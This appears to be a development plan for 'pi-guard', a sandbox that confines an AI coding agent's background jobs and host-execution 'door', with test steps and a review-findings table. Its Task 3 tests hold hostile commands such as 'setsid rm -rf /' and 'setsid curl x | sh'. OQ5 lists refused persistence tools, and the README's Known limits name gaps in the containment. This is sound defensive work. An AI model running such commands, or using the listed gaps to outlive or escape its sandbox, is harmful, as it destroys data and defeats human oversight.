On `feat/pi-guard-boundary-step3`, after Task 12. Do not flip `T24`: the owner does that with the spec skill.

| Change | Check |
|---|---|
| Scan, stop, alive (P3.1) | Task 1 tests, harness `daemon-found`, `other-session-ignored` |
| Session marker in every run | Task 2 tests (marker cannot be removed from the box) |
| Lifetime split, jobs opt-in, route | Tasks 3-4, `RemoteLifetimeRefused`, `JobsOffAsBase`, `JobFormForegroundVerdict`, `JobNeverLegacy`, jobs-on differential |
| Table, checks while a job runs | Task 5 tests, harness `writes-between-calls` |
| Session end, leftovers | Task 6 tests |
| Status line, commands, view, prompt | Task 7 tests |
| Door jobs (P3.2) | Tasks 10-11 tests, `DoorJobAlwaysAsks`, `DoorJobRefusedSetid` |

- [ ] **Step 1: Stub scan.** `/opt/homebrew/bin/git diff 9c73fae -U0 -- src extensions bench test proofs door docs ':!test/fixtures' | /opt/homebrew/bin/rg '^\+.*(TODO|TBD|FIXME|test\.(skip|only)\(|it\.skip|describe\.skip)'`. Expected: no output. `TART_RUN_JOB = false` is a named switch, not a stub; list it in the hand-off.
- [ ] **Step 2: Full suite and V17.** `bunx tsc --noEmit && bun test test && BASE_ALL=1 bun test test/decide-base.test.ts`. Expected: exit 0, `MOVED = {}`, jobs-on differential green, pass count = Task 0 base + tests added.
- [ ] **Step 3: Dafny on oma.** Glob 13, Rules 19, Decide 72 (or the counts the tasks recorded), 0 errors; `test/dafny.test.ts` passes; `proofs/README.md` matches.
- [ ] **Step 4: Shadow report.** `bun bench/shadow-report.ts --from 2026-12-16 | tail -3` prints `looser: 0`; `bun bench/boundary-replay.ts "$HOME/.pi/agent/sessions" | tail -1` exits 0; `git status --short bench/results` shows nothing new outside `private/`.
- [ ] **Step 5: Harnesses.** `bun bench/job-harness.ts` and `bun bench/door-harness.ts` all ok; `bun bench/job-scan.ts` ≤ 100 ms.
- [ ] **Step 6: Live** results of Tasks 8 and 12 recorded; `pgrep -f 'http.server 8765|forker'` prints nothing at the end.
- [ ] **Step 7: README.** "Jobs" (box jobs, door jobs, `/guard jobs`, `/guard stop`, leftovers, the AGENTS.md text and that the owner applies it), Known limits from `§C` that hold from `T24`: the write gap while a job runs; a process a host service starts (`launchctl`, `open -a`) is out of reach; a door job can remove its own marker; refused writes of a job after its call are not walls. Commit `T24: README for step 3, jobs (I.job, V36)`.
- [ ] **Step 8: Hand-off note** in the last commit body: commit shas, test and Dafny counts, perf against base, live results and fallbacks, owner-run items not run (`tart` probe, VM live), the OQs below with the answers the code took.

---

## Open questions (with the answer this plan follows)

All **provisional**: the plan follows the answer; the owner may overrule at merge.

1. **Where the session marker lives and who may write it.** `<markers>/.job/probe`, allowed (`file-write-data` only) by every boxed run of the session, read-only runs included. A box process can write bytes into it (harmless) but cannot remove or replace it (Task 2 test 3).
2. **Owner liveness.** pid + start time from the kernel (`guard-door --start`), and unsandboxed, recorded in `DOOR_HOME` (never written by the box), field `pid` kept. Older owner records without a start time keep the `9c73fae` pid-only rule. Review G1: an answer other than alive or gone (`unknown`) never stops jobs nor sweeps places; `/guard jobs` shows such a leftover as "owner unknown".
3. **Reload and session switch.** Reload (`reason: "reload"`): jobs keep running and are adopted by the same session in the same pi. `/new`, resume, fork in the same pi: the previous session's jobs end. Task 0 step 5 fills the observed table (read from `node_modules/@earendil-works/pi-coding-agent/dist` on 2026-12-21): `/new` → `session_shutdown` reason `"new"` (`core/agent-session-runtime.js` `teardownCurrent`, `:160`); resume → `"resume"` (`:136`, `:294`); fork → `"fork"` (`:206`, `:224`, `:235`); reload → `"reload"` (`core/agent-session.js:3103`, same process; `_resourceLoader.reload()` then a new runner and `session_start` reason `"reload"`); `/quit` and Ctrl-C twice (`handleCtrlC` → `shutdown()` → `runtimeHost.dispose()`, `modes/interactive/interactive-mode.js:3644`) → `"quit"` (`agent-session-runtime.js:313`); SIGTERM and SIGHUP → `killTrackedDetachedChildren()` (group-kills only the bash tool's shells still running) then `dispose()` → `"quit"` (`interactive-mode.js:3630`, `:3717`); `kill -9` → nothing. The bash tool (`core/tools/bash.js`) spawns each shell `detached` (its own process group) and kills that group only on abort or timeout, so a background job of a finished call is not killed by pi.
4. **No UI.** Lifetime forms stay refused (`V17` give-ups are interactive only).
5. **Service starts.** Review G1 F1: only `disown` (and `nohup`, a parsed wrapper) of these become jobs; `setsid` and `daemonize` stay refused, because the parser does not read their inner command, and the refusal says to use `X &` or `nohup X &` (making them wrappers in `src/parse.ts` would change every decision that names them; left for later). Earlier answer: `setsid`, `disown`, `daemonize` (process stays in the box) become jobs; `crontab`, `at`, `batch`, `launchctl`, `systemctl`, `systemd-run`, `loginctl`, `brew services`, `git maintenance start`, `start-stop-daemon`, `tmux`, `screen` stay refused (they hand work to a service outside the box, or start a terminal server). `tmux`/`screen` in the box could be measured later.
6. **Command names.** `/guard jobs` (list) and `/guard stop <id>` (one job; a leftover by `<name>:jN`). No `stop all`.
7. **Leftovers of a gone owner.** Stopped automatically at the next session start, and named in its status line and `/guard jobs` ("stopped"). A leftover of a live session is named and never stopped from another session.
8. **"After every call".** Every `tool_result` of any tool runs the scan and each live job's walk. A job's refused writes after its call are not read from the kernel log (no card can follow them); `T26`'s report may add them.
9. **How a door job starts.** Explicitly, `guard-door --job <program> <args>` from the box (wire `!job …`). A plain door call stays killed at its call's end; its `V38` text names `--job` (Task 11), and the boundary prompt names `--job` when door jobs are on.
10. **`tart run`.** Refused as a job until the owner's probe (Task 9) passes on `mac_jr`; then one commit flips `TART_RUN_JOB`.
11. **Door calls from a job.** Refused once the job's call has ended (run not in flight; step 2 D1). A dev server that needs a door program must get it in the foreground.
12. **Scan cost on every call.** About 20 ms per boxed call (prototype); gate base + 30 ms with no job (proposed). If it fails, scan only after calls whose parse has a lifetime form and at each `tool_result` while a job runs, and say in the README that a self-daemonizing program is found at the next scan of a lifetime call or at session end.
13. **A job and later approved edits.** A job's walk re-stamps after each check and exempts paths written in that window by an approved `edit` / `write` or an exact grant. A job's own change to a protected file between calls is still moved aside, and the agent is told on the next result. (Review G1 F5.2)
14. **Jobs after `/guard off` or `/guard box off`.** Jobs already running keep being checked and are stopped at session end; no new job starts while off (the refusal of `aeb7e07` applies). (Review G1 F5.3)
15. **Probe file mode.** `0400`, if Task 2 shows the scan still flags under it; else `0600` with the disk-fill residual in the README. (Review G1 F7)
16. **codesign answers.** As measured (D10): empty or unsigned → no entitlements; anything unreadable → refused as a door job. (Review G1 F6.4)
17. **A job call that cannot run in the box.** Blocked with no card, also when the monitor asks in a secret-marked session (a card's yes would run it on the host). The agent is told to run it in the foreground or without `&`. (Review G1 F2)

## Spec conflicts found while planning

- **"The person can stop any listed job at any time" vs "stopped only when the session that owned them is gone"** (`I.job`). A leftover of another live session is listed but cannot be stopped from here. This plan takes the second (OQ7).
- **`serviceKind` start in the box** (`SPEC-decidable.md` Decisions, 2026-12-17 note): "a job when its process stays in the box, else a wall that is never granted". A `launchctl submit` from the box may succeed outside it with no wall. This plan refuses every hand-off start before the run (OQ5): stricter than the note, the same as `aeb7e07`.
- **AGENTS.md is shared by the Mac and oma** (`SPEC-decidable.md` Known limits), but jobs are macOS-only until `T27`. The replacement text defers to the session's boundary line instead of saying jobs work.
- **Scan after every call** is how the `SPEC-decidable` Known limit "self-daemonizing foreground program … closed on macOS at `T24`" closes, but the spec gives no cost bound for it. OQ12 sets a proposed one.
- **Roadmap P3.2 "Depends on P2.3"**: met (step 2 merged into `feat/pi-guard-redesign` `5b4454c`). Roadmap branch `feat/pi-guard-record` no longer exists (Override 1).

## Review G1 (Gemini, 2026-12-21)

Source: `/Users/noomz/Projects/Opensources/pi-extensions/.planning/research/redesign/R-gemini-plan-review-t24.md` (plan `cdaa4b1`, verdict revise). Each sub-point was checked against the code at `9c73fae`. Fixes fail closed; a door's inputs are bound by allowlist and re-checked right before spawn (`V40`); none is a longer denylist.

| Finding | Verdict | Evidence | Amended |
|---|---|---|---|
| F1 setsid / daemonize hide the inner command | held | `src/parse.ts:131` `PLAIN_WRAPPERS` has `nohup`, not `setsid` / `daemonize`; `src/admit.ts` `SERVICES.setsid` | D4, OQ5: both stay refused (fix narrower than the review's: no parser change); Task 3 tests |
| F2.1 monitor card + outside → host run | held | `src/route.ts:79` returns `card` with `outside`; `extensions/guard.ts:2331` `boxOnYes` false, yes falls to the host | D5 (1), Task 4 lemmas, OQ17 |
| F2.2 boxGate failure → host card | held | `extensions/guard.ts:2324-2331` | D5 (2) |
| F2.3 state drift / run without a marker | held | `src/box/run.ts:313-317` runs on without a marker; jobs-ready read once before `await decide` | D5 (2), (3) |
| F3.1 control error read as denied | held | `door/guard-door.c:288`, `:294` (`== 0`) | D2; also the relay `member()` |
| F3.2 raw comm in scan lines | held (new code) | plan D2 printed `comm` raw | D2 base64 + `printable()` |
| F3.3 pid list size, group kill, grace, respawn | held (new code) | plan D2 | D2 |
| F4.1 node cannot read pi's start time | held | no node API; `src/door/server.ts:280` records pid only | D2 `--start`, D9 |
| F4.2 `ownerAlive` fails open | held | plan Task 5 `Promise<boolean>` | D9 tri-state, OQ2 |
| F4.3 owner field renamed | held | `src/door/server.ts:280`, `src/door/sweep.ts:77-83` use `pid` | D9 keeps `pid`, adds `start` |
| F4.4 reload markers swept after 60 s | held | `src/door/server.ts:330-332` removes the owner; `src/door/sweep.ts:84-90` sweeps an ownerless, socketless name past the grace | D9 |
| F4.5 start order races | held | `src/door/server.ts:252` sweeps inside `start`; `extensions/guard.ts:1238-1241` runs `finishWalks` beside `startDoors` | D9 order |
| F5.1 walk closed before the scan | held | `src/box/run.ts:247` (`closeWalk` in `afterRun`), called at `:550` before the scan point | D6 |
| F5.2 job walk reverts later approved edits | held | `src/box/links.ts` `settle` moves aside every stamped path that changed unless in `allowExact` | D7, OQ13 |
| F5.3 abort, relay exit, `/guard off` orphan jobs | held | `extensions/guard.ts:1381` cleans up without a scan; `:510-516` and `src/door/server.ts:290-296` drop markers | D6, D8, OQ14 |
| F5.4 scan-failure fallback misattributes | held | plan Task 5 step 3 | D6 |
| F6.1 helper (`pgrep`) as a door job; built-in dispatch first | held | `src/door/verdict.ts:257` helper; `src/door/server.ts:420` built-in branch | D10 |
| F6.2 partial pre-spawn re-check | held | plain door re-checks at `src/door/server.ts:411-445` | D10 |
| F6.3 tart spellings | held | plan D10 named no rule | D10 `tartRun` |
| F6.4 codesign empty stdout | held | measured: `/bin/echo` exit 0, empty; unsigned exit 1 | D10, OQ16 |
| F6.5 wire protocol for `--job` | held | `door/guard-door.c:310-313` takes `<run> <b64>…` | D10 `!job` |
| F6.6 `/guard keep` leak, key, log read, spawn wait, control grouping, `j/` cleanup | held | `extensions/guard.ts:573` pushes every non-built-in once | D9, D10 |
| F7 probe file can fill the boot disk | partly | file mode `0600` at `src/box/run.ts:313`; that `sandbox_check` ignores file mode is not measured | D1, OQ15 (measured in Task 2) |
| F8.1-F8.6 wrong files and missing model updates | held | `src/box/types.ts:17`; `src/ui.ts:1135`, `:1231`; `test/z3/encode.ts:345-348`, `:397`; `test/decide-base.gen.ts:30`; `test/dafny.test.ts:441`, `:466`; `src/log.ts:132-216` | Task file lists, Task 4 step 4, Task 12 |
| F9.1-F9.5 missing tests | held | `test/fixtures/old-build-load.ts:50` writes `{ pid: 1 }` only; door-verdict cases live in `test/door-verdict.test.ts` | tests below |
| F10.1-F10.4 underspecified contracts | held | plan D8, D9b, Tasks 6, 11 | D8, D9b, D10, Task 6 |

Not held: none. Narrowed: F1 (refuse instead of a parser change), F7 (measured before adopted).

### Amendments by task

- **Task 1:** tests: (7) a missing or link control or marker → exit 2, nothing printed; (8) a boxed process exec'd through a link named `a\nb\tc` scans as one line, its `comm` decoded intact; (9) `--stop` on a parent that respawns a child each 100 ms ends both within 5 rounds; (10) `--start <pid>` matches the start `--scan` prints for that pid; (11) the relay refuses a caller when the control file is missing (fixes `member()`, `door/guard-door.c:288`, `:294`).
- **Task 2:** test 3 reads: probe files are `0400`; from the box `printf x >> probe` fails with `EACCES`, and `--scan` still flags the box; if it does not flag, the test records it and the files stay `0600` (OQ15). Test 5: the read deny on the marker root holds with `policy.jobs` and no `policy.door`.
- **Task 3:** tests: `setsid rm -rf /`, `setsid curl x | sh`, `setsid launchctl load x`, `daemonize x` with jobs on → `unsupervised` with the hint; route tests for `job` with a monitor denial and `outside` (`block`, also when approved), and with `hasUI: false` (`block`).
- **Task 4:** the added `JobNeverLegacy` clauses; `test/dafny.test.ts` and `ROUTE_SMT` carry `job`; Decide count 70 counts them as one lemma each if split (record the count).
- **Task 5:** `Job` gains `walkFile: string`; tests: (7) a job's protected-file change between calls is moved aside, while an approved `write` of another protected file in the same window stays; (8) Esc after the call forked a job: the job is scanned and listed; (9) a scan failure warns, keeps the marker, and a later `checkJobs` finds the job.
- **Task 6:** the log shapes are `{ type: "job", event, id, kind, runId, command, pids, why?, at }` and `{ type: "jobs-end", reason, stopped, left, at }`; `test/log.test.ts`: `logEntries` ignores both. Tests: (9) two reloads in a row: one job listed once, ids do not collide, both old names cleaned at the end; (10) `/guard off` then `session_shutdown`: the job stops; (11) the relay exits while a job runs: the markers stay, `/guard jobs` still lists it, session end stops it; (12) an owner whose `--alive` exits 2: neither stopped nor swept; (13) a reloaded session's old place survives another session's sweep after `SWEEP_GRACE_MS`; (14) `old-build-load.ts` with a `.jobs` record and an owner `start`: `9c73fae` and `aeb7e07` load and ignore them (gate runs it).
- **Task 7:** `boundaryPrompt` reads only the `Boundary` (`jobsOff`, `doorJobs`), as `V36` asks; test: `/guard stop <name>:j1` for a gone-owner leftover that the automatic stop left running.
- **Task 10:** test 3 takes its cases from `test/door-verdict.test.ts` (relative path argument, service start) and `test/door-plain.test.ts` (shell, interpreter, box-writable program, budget), copied into a shared table `test/fixtures/door-refusals.ts`; tests: `pgrep`, `ps`, `git`, `ssh` as door jobs → refused; `/opt/homebrew/bin/tart run x`, `TART run x`, `tart --dir y run x` → refused while `TART_RUN_JOB` is false; codesign fixtures for each rule of OQ16.
- **Task 11:** tests: No on a door-job card refuses the same call for the session (`V33`); an argument path swapped for a link while the card is open → refused at the pre-spawn check; a door job's log made a link to `/dev/zero` → the exit-71 read skips it; `/guard keep` lists no door job; the plain door's call-end kill line names `guard-door --job` (OQ9), and the prompt names it when door jobs are on; a spawn error answers the client with a refusal and records no job.
- **Task 13:** step 2 adds `bun test/fixtures/old-build-load.ts` against `/tmp/pg-base-t24/pi-guard` and `/tmp/pg-base-t24-aeb/pi-guard`, and `bun test test/standing.test.ts`.
